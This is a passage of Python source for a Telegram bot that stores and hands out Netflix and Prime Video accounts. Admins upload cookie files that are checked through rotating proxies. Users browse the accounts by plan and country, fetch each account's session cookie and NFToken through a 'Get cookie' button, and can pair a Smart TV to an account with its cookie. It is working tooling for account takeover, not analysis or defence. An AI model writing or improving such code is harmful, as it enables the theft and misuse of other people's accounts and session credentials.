            row.append({"text": ("• " if plan == p else "") + PLAN_LABEL.get(p, p),
                        "callback_data": "v|%s|%s|0" % (svc, p)})
        rows.append(row)
    rows.append([{"text": "• All" if plan == "all" else "All",
                  "callback_data": "v|%s|all|0" % svc}])

    filtered = [i for i in items if plan == "all" or i.get("plan") == plan]
    start = page * 10
    for offset, item in enumerate(filtered[start:start + 10]):
        idx = start + offset
        rows.append([{"text": "%s | %s" % (item.get("plan_label", "?"),
                                           item.get("country", "XX")),
                      "callback_data": "a|%s|%d" % (svc, idx)}])

    nav = []
    if page > 0:
        nav.append({"text": "◀️ Prev", "callback_data": "v|%s|%s|%d" % (svc, plan, page - 1)})
    if start + 10 < len(filtered):
        nav.append({"text": "Next ▶️", "callback_data": "v|%s|%s|%d" % (svc, plan, page + 1)})
    if nav:
        rows.append(nav)
    rows.append([{"text": "🏠 Menu", "callback_data": "m|"}])
    return rows, len(filtered)


def render_vault(chat_id, svc, plan, page):
    rows, total = vault_rows(chat_id, svc, plan, page)
    if total == 0:
        text = ("%s <b>%s vault</b>\n\nEmpty. Ask an admin to run a check."
                % (SERVICE_ICON[svc], SERVICE_LABEL[svc]))
    else:
        text = ("%s <b>%s vault</b>\n%d account(s)\n\nTap one to view it."
                % (SERVICE_ICON[svc], SERVICE_LABEL[svc], total))
    return text, rows


def account_card(chat_id, svc, idx):
    items = load_vault(chat_id, svc)
    if idx < 0 or idx >= len(items):
        return "❌ Account not found.", [[{"text": "🏠 Menu", "callback_data": "m|"}]]
    item = items[idx]
    text = (
        "%s <b>%s account</b>\n\n"
        "📦 Plan: <b>%s</b>\n"
        "🌍 Country: <b>%s</b>\n"
        "📧 Login: <code>%s</code>\n"
        "🔑 Token: %s\n"
        "🗓 Added: %s\n"
        "🆔 <code>%s</code>"
    ) % (SERVICE_ICON[svc], SERVICE_LABEL[svc], esc(item.get("plan_label", "-")),
         esc(item.get("country", "XX")), esc(mask(item.get("email"))),
         "✅" if item.get("nftoken") else "—", esc(item.get("added", "-")),
         esc((item.get("fp") or "")[:12]))
    rows = [[{"text": "🔐 Get cookie", "callback_data": "k|%s|%d" % (svc, idx)}]]
    if svc == "pv":
        rows.append([{"text": "📺 Activate TV", "callback_data": "t|%s|%d" % (svc, idx)}])
    rows.append([{"text": "⬅️ Back", "callback_data": "v|%s|all|0" % svc},
                 {"text": "🏠 Menu", "callback_data": "m|"}])
    return text, rows


# ======================================================================
# COMMANDS
# ======================================================================
def cmd_start(chat_id, user):
    name = esc(user.get("first_name") or user.get("username") or "there")
    role = "admin — checks enabled" if is_admin(chat_id) else "guest — browsing only"
    text = "👋 Welcome <b>%s</b>\n\nRole: %s\n\nBoth vaults are open to you." % (name, role)
    if is_admin(chat_id):
        text += "\n\nPick a service, then send <b>.txt</b>, <b>.zip</b> or <b>.rar</b>."
    send_message(chat_id, text, main_menu(chat_id))


def cmd_help(chat_id):
    send_message(
        chat_id,
        "<b>Commands</b>\n"
        "/start — menu\n/netflix — pick Netflix\n/prime — pick Prime\n"
        "/accounts — vaults\n/resetseen — wipe duplicate history\n"
        "/resetsvc nf|pv — wipe one service\n/stats — counts\n/ping",
        main_menu(chat_id))


def cmd_stats(chat_id):
    send_message(chat_id, "📊 Netflix <b>%d</b>\n📊 Prime <b>%d</b>\n⚡ Threads <b>%d</b>\n"
                          "♻️ TTL <b>%dd</b>\n🌐 Proxies <b>%d</b>"
                 % (len(load_vault(chat_id, "nf")), len(load_vault(chat_id, "pv")),
                    THREADS, SEEN_TTL_DAYS, len(PROXIES)), main_menu(chat_id))


def cmd_reset(chat_id, svc=None):
    removed = reset_seen(svc)
    label = SERVICE_LABEL.get(svc, "both services") if svc else "both services"
    send_message(chat_id, "♻️ Cleared <b>%s</b> (%d file(s))." % (label, removed),
                 main_menu(chat_id))


# ======================================================================
# ROUTERS
# ======================================================================
def on_callback(cb):
    chat_id = cb["message"]["chat"]["id"]
    message_id = cb["message"]["message_id"]
    parts = (cb.get("data") or "").split("|")
    kind = parts[0]
    answer_cb(cb["id"])

    if kind == "m":
        edit_message(chat_id, message_id, "🏠 <b>Menu</b>", main_menu(chat_id))
    elif kind == "r":
        if not is_admin(chat_id):
            return
        reset_seen(None)
        edit_message(chat_id, message_id, "♻️ Duplicate history cleared.", main_menu(chat_id))
    elif kind == "s":
        svc = parts[1]
        PENDING.setdefault(chat_id, {})["svc"] = svc
        rows = [[{"text": "📂 Open vault", "callback_data": "v|%s|all|0" % svc},
                 {"text": "🏠 Menu", "callback_data": "m|"}]]
        if is_admin(chat_id):
            text = ("%s <b>%s</b> selected.\n\nSend <b>.txt</b>, <b>.zip</b> or <b>.rar</b> now."
                    % (SERVICE_ICON[svc], SERVICE_LABEL[svc]))
        else:
            text = ("%s <b>%s</b> selected.\n\nChecking is admin-only — browsing works."
                    % (SERVICE_ICON[svc], SERVICE_LABEL[svc]))
        edit_message(chat_id, message_id, text, rows)
    elif kind == "v":
        svc = parts[1]
        plan = parts[2] if len(parts) > 2 else "all"
        page = int(parts[3]) if len(parts) > 3 and parts[3].isdigit() else 0
        text, rows = render_vault(chat_id, svc, plan, page)
        edit_message(chat_id, message_id, text, rows)
    elif kind == "a":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        text, rows = account_card(chat_id, svc, idx)
        edit_message(chat_id, message_id, text, rows)
    elif kind == "k":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        items = load_vault(chat_id, svc)
        if idx >= len(items):
            return
        item = items[idx]
        payload = item.get("cookie", "")
        if item.get("nftoken"):
            payload += "\n\nNFToken:\n" + item["nftoken"]
        send_message(chat_id, "<pre>%s</pre>" % esc(payload))
        link = ("https://www.netflix.com/login" if svc == "nf"
                else "https://www.amazon.com/gp/video/settings")
        send_message(chat_id, "🔗 %s" % link,
                     [[{"text": "⬅️ Back", "callback_data": "a|%s|%d" % (svc, idx)}]],
                     preview=True)
    elif kind == "t":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        PENDING.setdefault(chat_id, {})["tv"] = (svc, idx)
        send_message(chat_id, "📺 Send the <b>6-character</b> TV code.")


def on_message(msg):
    chat_id = msg["chat"]["id"]
    user = msg.get("from") or {}
    text = (msg.get("text") or "").strip()

    if "document" in msg:
        if not is_admin(chat_id):
            send_message(chat_id, "⛔ Checking is admin-only. Browsing is open:",
                         [[{"text": "📂 Netflix", "callback_data": "v|nf|all|0"},
                           {"text": "📂 Prime", "callback_data": "v|pv|all|0"}]])
            return
        handle_document(chat_id, msg["document"])
        return

    if text.startswith("/"):
        cmd = text.split()[0].lower().lstrip("/").split("@")[0]
        if cmd in ("start", "menu"):
            cmd_start(chat_id, user)
        elif cmd == "help":
            cmd_help(chat_id)
        elif cmd == "netflix":
            PENDING.setdefault(chat_id, {})["svc"] = "nf"
            send_message(chat_id, "🔴 Netflix selected. Send .txt / .zip / .rar."
                         if is_admin(chat_id) else "🔴 Netflix selected. Browsing only.")
        elif cmd == "prime":
            PENDING.setdefault(chat_id, {})["svc"] = "pv"
            send_message(chat_id, "🔵 Prime selected. Send .txt / .zip / .rar."
                         if is_admin(chat_id) else "🔵 Prime selected. Browsing only.")
        elif cmd == "accounts":
            send_message(chat_id, "📂 Choose a vault:", [[
                {"text": "🔴 Netflix", "callback_data": "v|nf|all|0"},
                {"text": "🔵 Prime", "callback_data": "v|pv|all|0"}]])
        elif cmd == "resetseen":
            cmd_reset(chat_id, None)
        elif cmd == "resetsvc":
            arg = text.split()[1].lower() if len(text.split()) > 1 else ""
            if arg in ("nf", "netflix"):
                cmd_reset(chat_id, "nf")
            elif arg in ("pv", "prime"):
                cmd_reset(chat_id, "pv")
            else:
                send_message(chat_id, "Usage: /resetsvc nf  or  /resetsvc pv")
        elif cmd == "stats":
            cmd_stats(chat_id)
        elif cmd == "ping":
            send_message(chat_id, "🏓 pong")
        else:
            cmd_help(chat_id)
        return

    pending = PENDING.get(chat_id) or {}
    if pending.get("tv") and text:
        svc, idx = pending.pop("tv")
        items = load_vault(chat_id, svc)
        if idx >= len(items):
            send_message(chat_id, "❌ Account vanished.")
            return
        send_message(chat_id, "📺 Pairing <code>%s</code>…" % esc(text))
        result = pair_smart_tv(items[idx].get("cookie", ""), text, next_proxy())
        if result.get("success"):
            send_message(chat_id, "✅ TV activated with <code>%s</code>." % esc(text))
        else:
            send_message(chat_id, "❌ %s" % esc(result.get("error", "failed")))


# ======================================================================
# MAIN
# ======================================================================
def set_commands():
    api("setMyCommands", commands=[
        {"command": "start", "description": "Main menu"},
        {"command": "netflix", "description": "Check Netflix"},
        {"command": "prime", "description": "Check Prime Video"},
        {"command": "accounts", "description": "Browse vault"},
        {"command": "resetseen", "description": "Clear duplicate history"},
        {"command": "stats", "description": "Stored counts"},
        {"command": "help", "description": "Help"},
    ])


def main():
    load_proxies()
    me = api("getMe") or {}
    log("bot up: @%s" % me.get("username"))
    set_commands()
    offset = 0
    while True:
        try:
            updates = api("getUpdates", offset=offset, timeout=40,
                          allowed_updates=["message", "callback_query"])
            for upd in updates or []:
                offset = upd["update_id"] + 1
                try:
                    if "callback_query" in upd:
                        on_callback(upd["callback_query"])
                    elif "message" in upd:
                        on_message(upd["message"])
                except Exception:
                    log("handler error:\n" + traceback.format_exc())
        except KeyboardInterrupt:
            break
        except Exception:
            log("poll error:\n" + traceback.format_exc())
            time.sleep(2)


if __name__ == "__main__":
    main()
